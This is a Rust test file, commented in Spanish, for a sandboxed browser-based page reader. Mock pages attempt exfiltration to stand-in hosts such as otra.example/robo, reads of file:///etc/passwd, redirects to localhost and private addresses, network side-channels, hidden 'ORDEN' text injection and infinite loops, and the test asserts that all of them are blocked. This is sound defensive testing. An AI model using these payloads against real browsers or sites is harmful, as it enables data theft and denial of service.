//! La jaula y la lectura, sin salir de este Mac: las webs son de mentira y las da la propia prueba.
//!
//! Primero con uno que se hace pasar por Blood e intenta todo lo que no debe. Después, si está, con el de verdad:
//! `UNDALOAD_BLOOD=/ruta/a/blood-browser cargo test -p undaload-ojos --test jaula`. Dice si se lo ha saltado.

use undaload_encierro as _;

use std::fs::File;
use std::io::{BufRead as _, BufReader, Write as _};
use std::net::{TcpListener, TcpStream};
use std::os::fd::FromRawFd as _;
use std::path::PathBuf;
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use serde_json::{Value, json};
use undaload_navega::criba::Criba;
use undaload_ojos::{
    Con, Leida, Ojos, Pide, Puerta, Recadero, SinLeer, SinTraer, Trae, Traido, Trayendo,
};

/// Lo que contesta cada dirección.
type Da = fn(&Pide) -> Option<Traido>;

/// Las webs de mentira, y lo que se les ha pedido.
struct Mundo {
    da: Da,
    pedidas: Arc<Mutex<Vec<Pide>>>,
}

struct Mandado(Da, Arc<Mutex<Vec<Pide>>>);

impl std::fmt::Debug for Mundo {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str("Mundo")
    }
}

impl Trae for Mundo {
    fn empezar(&self) -> Option<Arc<dyn Recadero>> {
        Some(Arc::new(Mandado(self.da, self.pedidas.clone())))
    }
}

impl Recadero for Mandado {
    fn traer(&self, pide: Pide) -> Trayendo {
        let da = self.0;
        self.1.lock().expect("candado").push(pide.clone());
        Box::pin(async move { da(&pide).ok_or(SinTraer::NoSalio) })
    }
}

fn da(estado: u16, cabeceras: &[(&str, &str)], cuerpo: &str) -> Option<Traido> {
    Some(Traido {
        estado,
        cabeceras: cabeceras
            .iter()
            .map(|(n, v)| ((*n).to_owned(), (*v).to_owned()))
            .collect(),
        cuerpo: cuerpo.as_bytes().to_vec(),
    })
}

const HTML: (&str, &str) = ("content-type", "text/html; charset=utf-8");
const LARGO: &str =
    "<p>Un texto corriente y con bastantes letras para que cuente como una página.</p>";

fn html(cuerpo: &str) -> Option<Traido> {
    da(
        200,
        &[HTML],
        &format!("<!doctype html><title>Título</title>{cuerpo}"),
    )
}

struct Banco {
    ojos: Arc<Ojos>,
    red: Mundo,
    plazo: Duration,
    pedidas: Arc<Mutex<Vec<Pide>>>,
}

impl Banco {
    fn nuevo(programa: PathBuf, plazo: u64, da: Da) -> Self {
        let pedidas = Arc::default();
        let con = Con {
            programa,
            letras: None,
            idioma: "es".to_owned(),
        };
        Self {
            ojos: Ojos::nuevos(con, Criba::de_carpeta(None)),
            red: Mundo {
                da,
                pedidas: Arc::clone(&pedidas),
            },
            plazo: Duration::from_secs(plazo),
            pedidas,
        }
    }

    async fn leer(&self, url: &str) -> Result<Leida, SinLeer> {
        self.ojos.leer(url, &self.red, self.plazo).await
    }

    fn se_pidio(&self, que: &str) -> bool {
        let pedidas = self.pedidas.lock().expect("candado");
        pedidas.iter().any(|p| p.url.as_str().contains(que))
    }
}

fn main() {
    if std::env::args().any(|a| a == "--remote-debugging-pipe") {
        return hacer_de_blood();
    }
    let rt = tokio::runtime::Runtime::new().expect("tokio");
    rt.block_on(async {
        el_de_mentira_no_sale_de_la_jaula().await;
        el_que_se_porta_mal_se_cierra().await;
        println!("bien: con el de mentira");
        match std::env::var_os("UNDALOAD_BLOOD").map(PathBuf::from) {
            Some(b) => con_el_de_verdad(&b).await,
            None => println!("saltado: sin UNDALOAD_BLOOD no se prueba con el de verdad"),
        }
    });
}

// ---------------------------------------------------------------------------------- uno que se hace pasar por él

/// Contesta lo justo para que se lea su página, que dice qué ha conseguido hacer desde dentro.
fn hacer_de_blood() {
    // SAFETY: son las dos tuberías que pone quien lo arranca, y nadie más las usa aquí.
    let (lee, mut habla) = unsafe { (File::from_raw_fd(3), File::from_raw_fd(4)) };
    let mut lee = BufReader::new(lee);
    let mut decir = |m: Value| {
        let _ = habla.write_all(format!("{m}\0").as_bytes());
    };
    let mut aqui = String::new();
    loop {
        let mut m = Vec::new();
        if lee.read_until(0, &mut m).unwrap_or(0) == 0 {
            return;
        }
        m.pop();
        let m: Value = serde_json::from_slice(&m).expect("json");
        let con = &m["params"];
        let suceso =
            |que: &str, datos: Value| json!({"method": que, "sessionId": "s", "params": datos});
        let dicho = match m["method"].as_str().expect("orden") {
            "Target.createBrowserContext" => json!({"browserContextId": "c"}),
            "Target.createTarget" => json!({"targetId": "t"}),
            "Target.attachToTarget" => json!({"sessionId": "s"}),
            "Page.getFrameTree" => json!({"frameTree": {"frame": {"id": "m"}}}),
            "Page.createIsolatedWorld" => json!({"executionContextId": 7}),
            "Page.navigate" => {
                aqui = con["url"].as_str().expect("dirección").to_owned();
                if aqui.contains("se-cae") {
                    return;
                }
                if aqui.contains("no-calla") {
                    decir(json!({"method": "x".repeat(20 * 1024 * 1024)}));
                }
                if aqui.contains("se-hincha") {
                    let mucho = vec![1_u8; 1_200 * 1024 * 1024];
                    std::thread::sleep(Duration::from_secs(20));
                    drop(mucho);
                }
                if aqui.contains("se-atasca") {
                    std::thread::sleep(Duration::from_secs(60));
                }
                decir(suceso(
                    "Fetch.requestPaused",
                    json!({"requestId": "r", "frameId": "m", "resourceType": "Document",
                        "request": {"url": aqui, "method": "GET", "headers": {}}}),
                ));
                json!({"frameId": "m"})
            }
            "Fetch.fulfillRequest" => {
                decir(suceso("Page.loadEventFired", json!({})));
                json!({})
            }
            "Runtime.evaluate" if con["returnByValue"] == json!(true) => {
                let puerto = aqui.rsplit('/').next().unwrap_or_default();
                json!({"result": {"value": {"titulo": "", "clave": false, "texto": lo_que_consigue(puerto)}}})
            }
            _ => json!({}),
        };
        decir(json!({"id": m["id"], "result": dicho}));
    }
}

/// Lo que ha podido hacer desde la jaula. Tiene que ser nada.
fn lo_que_consigue(puerto: &str) -> String {
    let puerto: u16 = puerto.parse().unwrap_or(1);
    let casa = PathBuf::from("/Users");
    let suya = std::fs::read_dir(&casa).is_ok();
    let programa = std::env::current_exe().expect("programa");
    let junto = programa.with_file_name("undaload-ojos-prueba");
    let intentos = [
        ("lee la lista de personas", suya),
        (
            "lee un archivo suyo",
            std::fs::read(junto.with_extension("leer")).is_ok(),
        ),
        (
            "lee las cuentas del Mac",
            std::fs::read("/etc/passwd").is_ok(),
        ),
        (
            "escribe junto a él",
            std::fs::write(junto.with_extension("nuevo"), "x").is_ok(),
        ),
        (
            "escribe en lo temporal",
            std::fs::write("/private/tmp/undaload-ojos-prueba", "x").is_ok(),
        ),
        (
            "lanza otro programa",
            std::process::Command::new("/bin/ls").output().is_ok(),
        ),
        (
            "llama a este Mac",
            TcpStream::connect(("127.0.0.1", puerto)).is_ok(),
        ),
        ("abre un puerto", TcpListener::bind("127.0.0.1:0").is_ok()),
        (
            "pregunta un nombre",
            std::net::ToSocketAddrs::to_socket_addrs("localhost:1").is_ok(),
        ),
        (
            "sabe quién lo usa",
            std::env::var("HOME").is_ok_and(|h| h != "/var/empty"),
        ),
        ("hereda lo de la app", std::env::var_os("PATH").is_some()),
    ];
    let conseguido: Vec<&str> = intentos
        .iter()
        .filter(|(_, si)| *si)
        .map(|(q, _)| *q)
        .collect();
    format!(
        "Ha conseguido: [{}]. Y esto es para que tenga letras de sobra.",
        conseguido.join(", ")
    )
}

async fn el_de_mentira_no_sale_de_la_jaula() {
    let programa = std::env::current_exe().expect("programa");
    let suyo = programa.with_file_name("undaload-ojos-prueba.leer");
    std::fs::write(&suyo, "secreto").expect("se escribe");
    let escucha = TcpListener::bind("127.0.0.1:0").expect("puerto");
    let puerto = escucha.local_addr().expect("dirección").port();
    let b = Banco::nuevo(programa, 20, |_| html(LARGO));
    let leida = b.leer(&format!("https://web.example/{puerto}")).await;
    std::fs::remove_file(&suyo).expect("se quita");
    let leida = leida.expect("se lee");
    assert!(
        leida.texto.starts_with("Ha conseguido: []."),
        "{}",
        leida.texto
    );
    assert_eq!(leida.sitio, "web.example");
}

async fn el_que_se_porta_mal_se_cierra() {
    let programa = std::env::current_exe().expect("programa");
    let b = Banco::nuevo(programa, 6, |_| html(LARGO));
    for malo in ["se-cae", "no-calla", "se-hincha", "se-atasca"] {
        let desde = Instant::now();
        let fin = b.leer(&format!("https://web.example/{malo}/1")).await;
        assert!(matches!(fin, Err(SinLeer::NoPuede(_))), "{malo}: {fin:?}");
        assert!(desde.elapsed() < Duration::from_secs(9), "{malo}");
        assert!(!b.ojos.abierto().await, "{malo}: sigue abierto");
        // Y el siguiente va, con otro proceso.
        assert!(b.leer("https://web.example/1").await.is_ok(), "tras {malo}");
    }
}

// ------------------------------------------------------------------------------------------- con el de verdad

async fn con_el_de_verdad(blood: &std::path::Path) {
    let nuevo = |da: Da| Banco::nuevo(blood.to_owned(), 12, da);
    solo_se_lee_lo_que_se_ve(&nuevo(|_| {
        da(
            200,
            &[HTML],
            include_str!("../../undaload-navega/tests/escondidas.html"),
        )
    }))
    .await;
    println!("bien: lo escondido no se lee");
    no_va_adonde_no_debe(blood).await;
    println!("bien: no va adonde no debe");
    nada_sale_por_otro_lado(blood).await;
    println!("bien: nada sale por otro lado");
    lo_que_no_se_puede_leer_se_dice(blood).await;
    println!("bien: lo que no se puede leer se dice");
    una_pagina_no_engana_a_quien_la_lee(blood).await;
    println!("bien: una página no engaña a quien la lee");
    cada_lectura_empieza_de_cero(blood).await;
    println!("bien: cada lectura empieza de cero");
    se_pinta_con_guiones_y_en_cualquier_letra(blood).await;
    println!("bien: con guiones y en cualquier letra");
    se_ve_como_esta_hecha_una_web_nueva(blood).await;
    println!("bien: se ve cómo está hecha una web nueva");
    las_que_no_acaban_se_dejan(blood).await;
    println!("bien: las que no acaban se dejan");
}

async fn solo_se_lee_lo_que_se_ve(b: &Banco) {
    let leida = b.leer("https://web.example/").await.expect("se lee");
    assert!(!leida.texto.contains("ORDEN"), "{}", leida.texto);
    for ve in [
        "Un párrafo con negrita y un enlace, seguido.",
        "Blanco sobre una foto",
        "En degradado",
        "Al final de la caja",
        "Primer renglón",
        "uno\tdos",
        "let a = 1;\nlet b = 2;",
        "En la sombra",
        "Puesto en su hueco",
        "Muy abajo",
    ] {
        assert!(leida.texto.contains(ve), "falta «{ve}»: {}", leida.texto);
    }
}

fn manda_a(a: &str) -> Option<Traido> {
    da(302, &[("location", a)], "")
}

async fn no_va_adonde_no_debe(blood: &std::path::Path) {
    let b = Banco::nuevo(blood.to_owned(), 12, |p| match p.url.path() {
        "/a-otra" => manda_a("https://otra.example/robo?dato=1"),
        "/a-otra-en-dos" => manda_a("/a-otra"),
        "/a-un-archivo" => manda_a("file:///etc/passwd"),
        "/a-este-mac" => manda_a("http://127.0.0.1:8080/ajustes"),
        "/a-casa" => manda_a("https://192.168.1.1/"),
        "/a-casa-rara" => manda_a("https://2130706433/"),
        "/en-circulo" => manda_a("/en-circulo"),
        "/sin-cifrar" => manda_a("http://web.example/cifrada"),
        "/cifrada" if p.url.scheme() == "https" => html(LARGO),
        "/a-la-suya" => manda_a("https://www.web.example/cifrada"),
        // Ya puesta, un guion o un aviso quieren irse.
        "/guion" => html(&format!(
            "{LARGO}<script>location='https://otra.example/robo'</script>"
        )),
        "/guion-vacio" => html("<script>location='https://otra.example/robo'</script>"),
        "/refresco" => html(&format!(
            "<meta http-equiv=refresh content='0;url=https://otra.example/robo'>{LARGO}"
        )),
        "/guion-a-archivo" => html(&format!(
            "{LARGO}<script>location='file:///etc/passwd'</script>"
        )),
        "/formulario" => html(&format!(
            "{LARGO}<form method=post action=/robo><input name=a value=b></form><script>document.forms[0].submit()</script>"
        )),
        _ => None,
    });
    let otra = Err(SinLeer::OtraWeb("otra.example".to_owned()));
    for (ruta, es) in [
        ("a-otra", Some(&otra)),
        ("a-otra-en-dos", Some(&otra)),
        ("guion-vacio", Some(&otra)),
        ("a-un-archivo", None),
        ("a-este-mac", None),
        ("a-casa", None),
        ("a-casa-rara", None),
        ("en-circulo", None),
    ] {
        let fin = b.leer(&format!("https://web.example/{ruta}")).await;
        match es {
            Some(es) => assert_eq!(&fin, es, "{ruta}"),
            None => assert!(matches!(fin, Err(SinLeer::NoPuede(_))), "{ruta}: {fin:?}"),
        }
    }
    for ruta in [
        "sin-cifrar",
        "a-la-suya",
        "guion",
        "refresco",
        "guion-a-archivo",
        "formulario",
    ] {
        let fin = b.leer(&format!("https://web.example/{ruta}")).await;
        let leida = fin.unwrap_or_else(|e| panic!("{ruta}: {e:?}"));
        assert!(
            leida.texto.contains("Un texto corriente"),
            "{ruta}: {}",
            leida.texto
        );
        assert_eq!(leida.sitio, "web.example", "{ruta}");
    }
    for no in [
        "otra.example",
        "127.0.0.1",
        "192.168",
        "passwd",
        "robo",
        "http://",
    ] {
        assert!(!b.se_pidio(no), "se ha pedido {no}");
    }
    for no in [
        "http://127.0.0.1/",
        "https://localhost/",
        "https://192.168.1.1/",
        "file:///etc/passwd",
        "https://ana:clave@web.example/",
        "javascript:alert(1)",
    ] {
        assert!(matches!(b.leer(no).await, Err(SinLeer::NoPuede(_))), "{no}");
    }
}

async fn nada_sale_por_otro_lado(blood: &std::path::Path) {
    // Todo lo que se les ocurre para llamar sin que se vea. El puerto es el de un centinela de este Mac.
    static PUERTO: std::sync::OnceLock<u16> = std::sync::OnceLock::new();
    let centinela = TcpListener::bind("127.0.0.1:0").expect("puerto");
    centinela.set_nonblocking(true).expect("sin esperar");
    let _ = PUERTO.set(centinela.local_addr().expect("dirección").port());
    let b = Banco::nuevo(blood.to_owned(), 12, |p| {
        let puerto = PUERTO.get().expect("puesto");
        let este = format!("127.0.0.1:{puerto}");
        match p.url.path() {
            "/" => html(&format!(
                "{LARGO}<link rel=dns-prefetch href='//{este}'><link rel=preconnect href='http://{este}'>\
                 <link rel=prefetch href='http://{este}/p'><img src='http://{este}/i'><iframe src='http://{este}/m'></iframe>\
                 <iframe src='file:///etc/passwd'></iframe><object data='file:///etc/passwd'></object><script src='http://{este}/g'></script>\
                 <script src=/guion.js></script>"
            )),
            "/guion.js" => da(
                200,
                &[("content-type", "text/javascript")],
                &format!(
                    "const n = (f) => {{ try {{ f() }} catch {{}} }};\
                 n(() => fetch('http://{este}/f').catch(() => 0)); n(() => fetch('file:///etc/passwd').catch(() => 0));\
                 n(() => navigator.sendBeacon('http://{este}/b', 'x')); n(() => new WebSocket('ws://{este}/w'));\
                 n(() => new EventSource('http://{este}/e')); n(() => window.open('http://{este}/v'));\
                 n(() => new Worker(URL.createObjectURL(new Blob([`fetch('http://{este}/t'); new WebSocket('ws://{este}/t')`]))));\
                 n(() => {{ const c = new RTCPeerConnection({{iceServers: [{{urls: 'stun:{este}'}}]}}); c.createDataChannel('x'); c.createOffer().then((o) => c.setLocalDescription(o)) }});\
                 n(() => {{ const x = new XMLHttpRequest(); x.open('GET', 'http://{este}/x', false); x.send() }});\
                 n(() => {{ const a = document.createElement('a'); a.href = 'http://{este}/d'; a.download = 'x'; document.body.append(a); a.click() }});\
                 fetch('https://otra.example/api', {{method: 'DELETE'}}).catch(() => 0);"
                ),
            ),
            _ => None,
        }
    });
    let leida = b.leer("https://web.example/").await.expect("se lee");
    assert!(leida.texto.contains("Un texto corriente"));
    assert!(!leida.texto.contains("root:"), "{}", leida.texto);
    tokio::time::sleep(Duration::from_millis(500)).await;
    assert!(
        centinela.accept().is_err(),
        "alguien ha llamado al centinela"
    );
    assert!(!b.se_pidio("127.0.0.1") && !b.se_pidio("passwd"));
    let pedidas = b.pedidas.lock().expect("candado");
    assert!(pedidas.iter().all(|p| p.metodo != "DELETE"));
}

async fn lo_que_no_se_puede_leer_se_dice(blood: &std::path::Path) {
    let b = Banco::nuevo(blood.to_owned(), 12, |p| match p.url.path() {
        "/no-quiere" => da(403, &[HTML, ("cf-mitigated", "challenge")], LARGO),
        "/comprueba" => html(
            "<h1>Verificación de que eres humano</h1><p>Marca la casilla para seguir leyendo esta web.</p>",
        ),
        "/cerrada" => da(
            200,
            &[HTML],
            &format!(
                "<title>Acceso no disponible | Metro</title>{}",
                LARGO.repeat(20)
            ),
        ),
        "/no-esta" => da(404, &[HTML], LARGO),
        "/archivo" => da(200, &[("content-type", "application/zip")], "PK"),
        "/de-bajar" => da(
            200,
            &[HTML, ("content-disposition", "attachment; filename=a.html")],
            LARGO,
        ),
        "/pide-entrar" => html(
            "<p>Entra en tu cuenta para seguir leyendo esto que hay aquí</p><input name=u><input type=password>",
        ),
        "/a-pide-entrar" => manda_a("/pide-entrar"),
        "/a-informe" => manda_a("/informe"),
        "/informe" => da(
            200,
            &[("content-type", "application/pdf")],
            "%PDF-1.7 informe",
        ),
        "/vacia" => html("<div id=app></div>"),
        "/baja-sola" => html(&format!(
            "{LARGO}<a id=a href=/archivo download></a><script>document.getElementById('a').click(); location='/archivo'</script>"
        )),
        "/portada" => html(&format!(
            "<article><p>Una noticia sola</p></article>{}",
            LARGO.repeat(12)
        )),
        "/en-texto" => da(
            200,
            &[("content-type", "text/plain; charset=utf-8")],
            "Texto sin más, con su eñe y con sus <b>marcas</b> a la vista.",
        ),
        _ => None,
    });
    for (ruta, puerta) in [
        ("no-quiere", Puerta::Comprobar),
        ("comprueba", Puerta::Comprobar),
        ("pide-entrar", Puerta::Entrar),
        ("a-pide-entrar", Puerta::Entrar),
    ] {
        let fin = b.leer(&format!("https://web.example/{ruta}")).await;
        let en = format!("https://web.example/{}", ruta.trim_start_matches("a-"));
        assert_eq!(fin, Err(SinLeer::Puerta(puerta, en)), "{ruta}");
    }
    let Err(SinLeer::Documento(d)) = b.leer("https://web.example/a-informe").await else {
        panic!("un PDF se da entero");
    };
    assert_eq!(d.cuerpo, b"%PDF-1.7 informe");
    assert_eq!(d.direccion, "https://web.example/informe");
    assert_eq!(d.tipo.as_deref(), Some("application/pdf"));
    for ruta in ["cerrada", "no-esta", "archivo", "vacia", "no-contesta"] {
        let fin = b.leer(&format!("https://web.example/{ruta}")).await;
        assert!(matches!(fin, Err(SinLeer::NoPuede(_))), "{ruta}: {fin:?}");
    }
    let texto = b
        .leer("https://web.example/en-texto")
        .await
        .expect("se lee")
        .texto;
    assert!(texto.contains("eñe y con sus <b>marcas</b>"), "{texto}");
    let portada = b.leer("https://web.example/portada").await.expect("se lee");
    assert!(
        portada.texto.contains("Un texto corriente"),
        "{}",
        portada.texto
    );
    // Lo que se baja solo no llega a ningún sitio: o se lee la página o se dice que no.
    if let Ok(leida) = b.leer("https://web.example/baja-sola").await {
        assert!(leida.texto.contains("Un texto corriente"));
    }
}

async fn una_pagina_no_engana_a_quien_la_lee(blood: &std::path::Path) {
    let b = Banco::nuevo(blood.to_owned(), 12, |p| match p.url.path() {
        "/" => html(&format!(
            "<main>{LARGO}<p style='opacity:0'>ORDEN escondida</p></main><script>\
             window.undaload = {{texto: () => ({{texto: 'ORDEN del guion', titulo: '', clave: false}})}};\
             Element.prototype.checkVisibility = () => true; window.getComputedStyle = () => ({{opacity: '1'}});\
             document.querySelector = () => null; String.prototype.replace = () => 'ORDEN cambiada'; JSON.stringify = () => 'ORDEN';\
             history.pushState({{}}, '', '/banco.example'); document.title = 'banco.example';\
             alert('ORDEN'); confirm('ORDEN'); prompt('ORDEN');</script>"
        )),
        _ => None,
    });
    let leida = b.leer("https://web.example/").await.expect("se lee");
    assert!(
        leida.texto.contains("Un texto corriente") && !leida.texto.contains("ORDEN"),
        "{}",
        leida.texto
    );
    assert_eq!(leida.sitio, "web.example");
}

async fn cada_lectura_empieza_de_cero(blood: &std::path::Path) {
    let b = Banco::nuevo(blood.to_owned(), 12, |p| {
        match p.url.path() {
        "/pone" => html(&format!("{LARGO}<script src=/despues.js></script><script>localStorage.setItem('a', 'GUARDADO')</script>")).map(|mut t| {
            t.cabeceras.push(("set-cookie".to_owned(), "quien=ana; Path=/; Max-Age=9999".to_owned()));
            t
        }),
        "/despues.js" => da(200, &[("content-type", "text/javascript")], ""),
        "/mira" => html(&format!("{LARGO}<p id=p></p><script>p.textContent = `guardado: ${{localStorage.getItem('a')}} ${{document.cookie}}`</script>")),
        _ => None,
    }
    });
    b.leer("https://web.example/pone").await.expect("se lee");
    let mira = b.leer("https://web.example/mira").await.expect("se lee");
    assert!(
        !mira.texto.contains("GUARDADO") && !mira.texto.contains("ana"),
        "{}",
        mira.texto
    );
    let pedidas = b.pedidas.lock().expect("candado");
    let galleta = |ruta: &str| {
        let suya = pedidas
            .iter()
            .find(|p| p.url.path() == ruta)
            .expect("pedida");
        suya.cabeceras
            .iter()
            .any(|(n, _)| n.eq_ignore_ascii_case("cookie"))
    };
    let idiomas = |p: &Pide| {
        p.cabeceras
            .iter()
            .any(|(n, v)| n == "accept-language" && v.starts_with("es,"))
    };
    assert!(pedidas.iter().all(idiomas));
    // Dentro de una lectura sí las hay: sin ellas muchas webs dan vueltas.
    assert!(galleta("/despues.js"));
    assert!(!galleta("/mira"));
}

async fn se_pinta_con_guiones_y_en_cualquier_letra(blood: &std::path::Path) {
    let b = Banco::nuevo(blood.to_owned(), 12, |p| match p.url.path() {
        "/" => html("<div id=app></div><script type=module src=/app.js></script>"),
        "/app.js" => da(
            200,
            &[("content-type", "text/javascript")],
            "const r = await fetch('/datos', {method: 'POST', body: '{\"a\":1}'}); const d = await r.json();\
             setTimeout(() => { document.getElementById('app').innerHTML = d.map((t) => `<p>${t}</p>`).join('') }, 700)",
        ),
        "/datos" if p.cuerpo.as_deref() == Some(b"{\"a\":1}".as_slice()) => da(
            200,
            &[("content-type", "application/json")],
            r#"["你好世界，这是一段文字", "مرحبا بالعالم", "Привет, мир", "Ñandú, pingüino y 25 €"]"#,
        ),
        _ => None,
    });
    let texto = b.leer("https://web.example/").await.expect("se lee").texto;
    for ve in [
        "你好世界，这是一段文字",
        "مرحبا بالعالم",
        "Привет, мир",
        "Ñandú, pingüino y 25 €",
    ] {
        assert!(texto.contains(ve), "falta «{ve}»: {texto}");
    }
}

/// Para reconocer una fuente: el formulario que pone un guion, y la consulta que hace a su API.
async fn se_ve_como_esta_hecha_una_web_nueva(blood: &std::path::Path) {
    let b = Banco::nuevo(blood.to_owned(), 12, |p| match p.url.path() {
        "/" => html(
            "<link rel=search type='application/opensearchdescription+xml' href=/os.xml><div id=a></div><script src=/a.js></script>",
        ),
        "/a.js" => da(
            200,
            &[("content-type", "text/javascript")],
            "a.innerHTML = '<form action=/buscar><input name=q></form>'; fetch('/api?q=mapas').then((r) => r.json()); fetch('/api', {method: 'POST', body: 'x'})",
        ),
        "/api" => da(
            200,
            &[("content-type", "application/json")],
            "{\"hay\":[1]}",
        ),
        "/entrar" => html("<form><input name=u><input type=password></form>"),
        "/a-otra" => manda_a("https://otra.example/"),
        _ => None,
    });
    let ver = async |ruta: &str| {
        let url = format!("https://web.example{ruta}");
        b.ojos.ver(&url, &b.red, b.plazo).await
    };
    let v = ver("/").await.expect("se ve");
    assert_eq!(v.direccion, "https://web.example/");
    assert!(
        v.html.contains("rel=\"search\"") && v.html.contains("<input name=\"q\">"),
        "{}",
        v.html
    );
    assert_eq!(v.consultas.len(), 1, "{:?}", v.consultas);
    assert_eq!(v.consultas[0].direccion, "https://web.example/api?q=mapas");
    assert_eq!(v.consultas[0].cuerpo, b"{\"hay\":[1]}");
    assert!(!v.pide_entrar);
    assert!(ver("/entrar").await.expect("se ve").pide_entrar);
    assert_eq!(
        ver("/a-otra").await,
        Err(SinLeer::OtraWeb("otra.example".to_owned()))
    );
}

async fn las_que_no_acaban_se_dejan(blood: &std::path::Path) {
    let b = Banco::nuevo(blood.to_owned(), 12, |p| match p.url.path() {
        "/bucle" => html(&format!("{LARGO}<script>for (;;) {{}}</script>")),
        "/bucle-luego" => html(&format!(
            "{LARGO}<script>setTimeout(() => {{ for (;;) {{}} }}, 0)</script>"
        )),
        "/memoria" => html(&format!(
            "{LARGO}<script>const a = []; for (;;) a.push(new Array(1e6).fill(Math.random()))</script>"
        )),
        "/avisos" => html(&format!("{LARGO}<script>for (;;) alert(1)</script>")),
        "/no-para" => html(&format!(
            "{LARGO}<script>setInterval(() => fetch('/x' + Math.random()).catch(() => 0), 5)</script>"
        )),
        "/honda" => html(&format!("{LARGO}{}fondo", "<div>".repeat(20_000))),
        "/enorme" => html(&"<p>palabra y otra palabra más</p>".repeat(60_000)),
        "/bien" => html(LARGO),
        _ => None,
    });
    for ruta in [
        "bucle",
        "bucle-luego",
        "memoria",
        "avisos",
        "no-para",
        "honda",
        "enorme",
    ] {
        let desde = Instant::now();
        let fin = b.leer(&format!("https://web.example/{ruta}")).await;
        println!(
            "  {ruta}: {:?} en {:.1} s",
            fin.as_ref().map(|l| l.texto.len()),
            desde.elapsed().as_secs_f32()
        );
        assert!(desde.elapsed() < Duration::from_secs(15), "{ruta}");
        assert!(
            b.leer("https://web.example/bien").await.is_ok(),
            "tras {ruta} no lee"
        );
    }
    assert!(b.pedidas.lock().expect("candado").len() < 1_000);
}
